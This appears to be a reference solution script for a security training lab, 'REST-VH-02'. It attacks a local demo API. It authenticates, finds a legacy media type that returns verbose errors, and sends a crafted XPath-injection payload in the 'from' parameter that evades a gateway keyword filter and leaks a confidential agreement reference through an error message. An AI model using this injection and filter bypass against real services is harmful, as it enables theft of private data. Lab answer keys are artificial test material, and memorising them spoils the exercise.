#!/usr/bin/env python3
"""REST-VH-02 reference solution: customer statements, verbose errors only for the old media type.

1. Sign in to the API as jordan.reyes (POST /api/auth/token).
2. Read /api/v2/openapi.json: GET /customers/{id}/statements answers application/json and a second media type,
   application/vnd.nexacorp.v1+json, which old app releases still request.
3. A quote in from= gives a generic 500 with JSON, but the old handler's exception and message with the v1 media
   type: the error is the channel. The API gateway refuses `or`, `and`, `|`, `//` and concat(, and from is limited
   to 96 characters.
4. Continue the location path instead of adding a union: close the predicate, climb from the amount attribute with
   ancestor::crm and select the factoring agreement's reference. The amount parser fails on it and the v1 error
   message quotes it.

Python 3 standard library only. Usage: solution.py [--url http://127.0.0.1:8780] [--password <password>]
"""
import argparse
import html
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

LAB = "REST-VH-02"
USERNAME = "jordan.reyes"
CUSTOMER = "C-20402"                       # any customer id works: the predicate is closed straight away
AGREEMENT = "FA-2026-03"                   # Treasury's factoring agreement named in the objective
PAYLOAD = "2026')]/ancestor::crm/finance/factoring/agreement[@id='" + AGREEMENT + "']/@reference[not(.='"


def log(message):
    print(f"[{LAB}] {message}", file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": LAB, **fields}))
    sys.exit(0 if ok else 1)


class Api:
    def __init__(self, base):
        self.base = base.rstrip("/")
        self.token = None

    def call(self, method, path, body=None, content_type=None, accept="application/json"):
        headers = {"Accept": accept}
        if self.token:
            headers["Authorization"] = f"Bearer {self.token}"
        if content_type:
            headers["Content-Type"] = content_type
        data = body.encode("utf-8") if isinstance(body, str) else body
        req = urllib.request.Request(self.base + path, data=data, method=method, headers=headers)
        try:
            with urllib.request.urlopen(req, timeout=20) as resp:
                return resp.status, resp.headers.get("Content-Type", ""), resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as err:
            return err.code, err.headers.get("Content-Type", ""), err.read().decode("utf-8", "replace")
        except (urllib.error.URLError, OSError) as err:
            finish(False, reason=f"cannot reach {self.base}: {getattr(err, 'reason', err)}")


def as_json(text):
    try:
        return json.loads(text)
    except ValueError:
        return {}


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8780")
    parser.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = parser.parse_args()
    if not args.password:
        print("Give --password or set LAB_ACCOUNT_PASSWORD (the lab account password from the dashboard).",
              file=sys.stderr)
        sys.exit(2)
    api = Api(args.url)

    # 1. An API token for the employee account.
    status, _, text = api.call("POST", "/api/auth/token",
                               f"<tokenRequest><username>{USERNAME}</username>"
                               f"<password>{html.escape(args.password)}</password></tokenRequest>",
                               "application/xml")
    token = re.search(r'token="([^"]+)"', text)
    if status != 200 or not token:
        finish(False, reason=f"API sign-in failed (HTTP {status})")
    api.token = token.group(1)
    log(f"API token for {USERNAME}")

    # 2. The OpenAPI description lists a second media type for the statements.
    status, _, text = api.call("GET", "/api/v2/openapi.json")
    doc = as_json(text)
    operation = ((doc.get("paths") or {}).get("/customers/{id}/statements") or {}).get("get") or {}
    content = ((operation.get("responses") or {}).get("200") or {}).get("content") or {}
    legacy = next((t for t in content if t != "application/json"), None)
    if not legacy:
        finish(False, reason="the statements operation documents no second media type")
    log(f"statements also answer {legacy}")
    path = f"/api/v2/customers/{CUSTOMER}/statements?from="

    def statement(value, accept):
        status, ctype, text = api.call("GET", path + urllib.parse.quote(value, safe=""), accept=accept)
        return status, ctype, as_json(text)

    status, _, body = statement("2026", "application/json")
    if status != 200 or not isinstance(body.get("lines"), list):
        finish(False, reason=f"the statement does not load (HTTP {status})")
    log(f"{len(body['lines'])} invoice(s) from 2026, total {body.get('total')}")

    # 3. The error channel: generic for JSON, the old handler's exception for the v1 media type.
    status, _, body = statement("2026'", "application/json")
    log(f"from=2026' with JSON: HTTP {status} {json.dumps(body)[:100]}")
    status, ctype, body = statement("2026'", legacy)
    if status != 500 or "exception" not in body:
        finish(False, reason=f"no verbose error for the v1 media type (HTTP {status}: {json.dumps(body)[:160]})")
    log(f"from=2026' with {legacy}: {body.get('exception')}: {body.get('message')}")
    status, _, body = statement("2026' or '1'='1", legacy)
    log(f"`or` is refused at the gateway: HTTP {status} {(body.get('error') or {}).get('code')}")

    # 4. Continue the path from the amount attribute to the agreement's reference (86 characters).
    log(f"from={PAYLOAD} ({len(PAYLOAD)} characters)")
    status, ctype, body = statement(PAYLOAD, legacy)
    found = re.search(r'For input string: "([^"]*)"', str(body.get("message") or ""))
    if status != 500 or not found:
        finish(False, reason=f"the payload did not reach the error message (HTTP {status}: "
                             f"{json.dumps(body)[:160]})")
    reference = found.group(1)
    log(f"{body.get('exception')}: {body.get('message')}")
    finish(True, factoring_reference=reference, agreement=AGREEMENT)


if __name__ == "__main__":
    main()
